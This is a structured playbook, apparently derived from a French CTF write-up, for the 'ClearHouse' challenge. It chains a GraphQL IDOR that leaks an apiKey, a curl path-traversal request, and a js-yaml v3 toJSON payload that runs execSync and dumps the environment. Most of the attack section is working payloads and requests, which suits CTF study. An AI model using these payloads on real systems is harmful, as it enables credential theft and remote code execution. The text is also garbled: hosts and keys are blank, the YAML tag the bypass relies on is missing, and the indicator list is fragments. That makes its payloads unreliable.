# ClearHouse — IDOR GraphQL + path traversal + js-yaml v3 RCE via toJSON

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2A3FE098C92414C8`
> Repository: DazBot13-boopt/ctf-writeups
> Original path: web/clearhouse.md
> Source: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/web/clearhouse.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `idor`
**Platform:** Unknown
**Difficulty:** 

## Description

Portail de paiement « ClearHouse » avec un gateway Express exposant GraphQL, un système de templates et un service interne report-core (Node + js-yaml v3, lancé via socat fork — un processus par connexion). Le flag se trouve dans l'environnement du conteneur report-core (FLAG=...), accessible uniquement après une chaîne de trois vulnérabilités.

## Concept

Portail de paiement « ClearHouse » avec un gateway Express exposant GraphQL, un système de templates et un service interne report-core (Node + js-yaml v3, lancé via socat fork — un processus par connexion). Le flag se trouve dans l'environnement du conteneur report-core (FLAG=...), accessible uniquement après une chaîne de trois vulnérabilités.

## Objective

Reproduce the documented solution for ClearHouse — IDOR GraphQL + path traversal + js-yaml v3 RCE via toJSON and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Le blocklist matche la forme littérale !!js/.... YAML permet d'écrire le même tag en
- forme verbatim (URI complète) :
- yaml
- ! "function(){ ... }"
- Vérifié hors-ligne avec js-yaml@3.15.2 : le tag est résolu, la fonction est construite.

## Tools

curl, socat

## Phases

### analysis: Étape 1 — IDOR GraphQL → apiKey du compte ops

La base de données contient un compte ops-internal (rôle ops, mot de passe null — jamais accessible via /login) et un payout id 1 qui lui appartient. createPayout accepte un correctsPayoutId arbitraire (aucune vérification de propriété), et le resolver du champ corrects fait db.getPayoutById(...) sans contrôle d'appartenance — tandis que le champ merchant sur le payout corrigé expose apiKey. Réponse : → x-api-key du compte ops obtenu.

Documented artifact:
mutation($c: String) {
  createPayout(amount: 1, correctsPayoutId: $c) {
    corrects {
      id amount status merchantId
      merchant { id name role apiKey }
    }
  }
}
# variables: {"c": "1"}

### analysis: Étape 1 — IDOR GraphQL → apiKey du compte ops (command 2)

La base de données contient un compte ops-internal (rôle ops, mot de passe null — jamais accessible via /login) et un payout id 1 qui lui appartient. createPayout accepte un correctsPayoutId arbitraire (aucune vérification de propriété), et le resolver du champ corrects fait db.getPayoutById(...) sans contrôle d'appartenance — tandis que le champ merchant sur le payout corrigé expose apiKey. Réponse : → x-api-key du compte ops obtenu.

Documented artifact:
{
  "corrects": {
    "merchantId": "ops-internal",
    "merchant": {
      "role": "ops",
      "apiKey": "ck_"
    }
  }
}

### analysis: Étape 2 — path traversal → reportCoreToken

Préfixer par plusieurs ../ : un seul est supprimé, les autres remontent. → {"reportCoreToken":""} (généré à chaque démarrage du conteneur).

```js
const name = String(req.query.name || '');
const safe = name.replace('../', '');        // une seule occurrence retirée
const target = path.join(TEMPLATE_DIR, safe);
fs.readFile(target, 'utf8', ...)
```

### analysis: Étape 2 — path traversal → reportCoreToken (command 2)

Préfixer par plusieurs ../ : un seul est supprimé, les autres remontent. → {"reportCoreToken":""} (généré à chaque démarrage du conteneur).

```bash
curl -s -G http://:/ops/templates/download \
  -H 'x-api-key: ' \
  --data-urlencode 'name=../../../../../../../app/config/internal-secrets.json'
```

### exploitation: Bypass du blocklist de tags

Le blocklist matche la forme littérale !!js/.... YAML permet d'écrire le même tag en forme verbatim (URI complète) : Vérifié hors-ligne avec js-yaml@3.15.2 : le tag est résolu, la fonction est construite.

Documented artifact:
! "function(){ ... }"

### analysis: De la fonction construite à l'exécution : toJSON

Une fonction construite ne s'exécute pas toute seule, mais JSON.stringify appelle toJSON() sur tout objet qui en possède un. Or js-yaml construit des fonctions JS : on peut donc fournir un objet dont la propriété toJSON est une fonction → elle est appelée pendant la sérialisation.

Documented artifact:
a:
  toJSON: ! >-
    function(){ return JSON.stringify(process.env) }

### analysis: Payload final

Réponse (extrait) :

Documented artifact:
a:
  toJSON: ! >-
    function(){
      try { return JSON.stringify(process.env) }
      catch(e) { return 'ERR='+e.message }
    }

**Expected:** {"a":"{ ... \"FLAG\":\"<REDACTED_FLAG>\", ... }"}

### analysis: Payload final (command 2)

Réponse (extrait) :

```bash
curl -s -X POST http://:/ops/render-report \
  -H 'Content-Type: text/plain' \
  -H 'x-api-key: ' \
  -H 'x-report-core-token: ' \
  --data-binary @payload.yaml
```

**Expected:** {"a":"{ ... \"FLAG\":\"<REDACTED_FLAG>\", ... }"}

### exploitation: Confirmation RCE complet

→ uid=0(root) gid=0(root) — le conteneur report-core tourne en root et le flag est dans son environnement. Note : new Function(...) n'a pas require en portée ; passer par process.mainModule.require('child_process') (valide dans un script CJS Node 20).

Documented artifact:
a:
  toJSON: ! >-
    function(){
      var cp = process.mainModule.require('child_process');
      return cp.execSync('id; env', {encoding:'utf8', timeout:6000});
    }

### analysis: Résultat

Flag lu dans la variable d'environnement FLAG du conteneur report-core.

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `DazBot13-boopt/ctf-writeups`
- Path: `web/clearhouse.md`
- Commit: `71fa81a37e3725bc3e52100f0353e77d5884b185`
- URL: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/web/clearhouse.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
